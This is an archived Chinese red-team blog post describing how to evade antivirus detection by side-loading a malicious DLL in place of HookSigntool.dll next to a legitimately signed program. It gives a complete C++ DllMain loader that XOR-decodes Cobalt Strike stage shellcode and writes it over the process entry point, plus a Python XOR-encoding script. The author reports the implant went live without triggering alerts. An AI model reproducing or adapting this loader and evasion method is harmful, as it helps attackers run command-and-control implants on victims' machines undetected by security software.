---
title: 免杀的实际测试
author: aiyakami
blog_name: Aiyakami的博客
blog_url: https://aiyakami.github.io/
source_url: https://aiyakami.github.io/2025/05/09/%E5%85%8D%E6%9D%80%E7%9A%84%E5%AE%9E%E9%99%85%E6%B5%8B%E8%AF%95output
published_at: '2025-05-09'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 试了一圈还是简单的白加黑效果最好，首先随便找一个带有正规数字签名的程序 ​​ 判断其内加载的dll，先将原本有的DLL给拖出去，然后运行，下面就可以尝试去劫持HookSigntool.dll ​​ 使用IDA逆向分析HookSigntool的导出函数
  ​​ ​​ 然后自行实现编写一个DLL，导出函数调用约定参数需要跟H...
license: 版权归原作者所有
content_hash: sha256:961b5876474c75380209e2115d4c0f043773544c4ee51497d51552ee972ab128
---

> **原文标题**：免杀的实际测试
> **作者 / 博客**：aiyakami（[Aiyakami的博客](https://aiyakami.github.io/)）
> **原文链接**：<https://aiyakami.github.io/2025/05/09/%E5%85%8D%E6%9D%80%E7%9A%84%E5%AE%9E%E9%99%85%E6%B5%8B%E8%AF%95output>
> **发布日期**：2025-05-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

试了一圈还是简单的白加黑效果最好，首先随便找一个带有正规数字签名的程序

​

![](./images/01.webp)

​

判断其内加载的dll，先将原本有的DLL给拖出去，然后运行，下面就可以尝试去劫持HookSigntool.dll

​

![](./images/02.webp)

​

使用IDA逆向分析HookSigntool的导出函数

​

![](./images/03.webp)

​

​

![](./images/04.webp)

​

然后自行实现编写一个DLL，导出函数调用约定参数需要跟HookSigntool的导出函数一致，在DLL_PROCESS_ATTACH中其实现自己的shellcode加载，这里我原本就是用的原版的cs的stage shellcode，不过被特征了，先进行异或加密，在writeprocessmemory之前再进行异或解密

```c++
#include <windows.h>
#include <Shlwapi.h>
#include<tlhelp32.h>
#include<tchar.h>
#pragma comment( lib, "Shlwapi.lib")
#include <Psapi.h>
#pragma comment(lib, "Psapi.lib")
EXTERN_C __declspec(dllexport) void __cdecl attach() {
    // 空实现
}

BOOL WINAPI DllMain(HMODULE hModule, DWORD dwReason, PVOID pvReserved)
{
    if (dwReason == DLL_PROCESS_ATTACH)
    {
        MessageBox(0,0,0,0);
        MODULEINFO moduleInfoe;
        SIZE_T bytesWritten;
        GetModuleInformation(GetCurrentProcess(), GetModuleHandle(NULL), &moduleInfoe, sizeof(moduleInfoe));
        unsigned char shellcode[] = "xxxx";
        int shellcode_size = sizeof(shellcode);
        for (size_t i = 0; i < shellcode_size; i++)
        {
            shellcode[i] = shellcode[i] ^ 3;
        }

        HANDLE currentProcess = GetCurrentProcess();
        WriteProcessMemory(currentProcess, moduleInfoe.EntryPoint, (LPCVOID)&shellcode, shellcode_size, &bytesWritten);

    }
    else if (dwReason == DLL_PROCESS_DETACH) {}
    return TRUE;
}
```

异或加密部分用的python脚本

```python
shellcode = (
    b""
)

# 对每个字节进行异或3操作
xor_key = 3
xor_shellcode = bytes([b ^ xor_key for b in shellcode])

# 格式化输出为C语言数组格式
def format_shellcode(data, bytes_per_line=16):
    lines = []
    for i in range(0, len(data), bytes_per_line):
        chunk = data[i:i+bytes_per_line]
        hex_str = "".join([f"\\x{b:02x}" for b in chunk])
        lines.append(f'"{hex_str}"')
    return "\n".join(lines)

# 输出结果
print("unsigned char shellcode[] = ")
print(format_shellcode(xor_shellcode))
```

然后用visual studio编译生成自己的恶意的HookSigntool.dll

​

![](./images/05.webp)

​

替换掉原本的HookSigntool.dll进行上线

​

![](./images/06.webp)

​

测试了一下里面的功能，都是可以正常使用的，不会触发告警
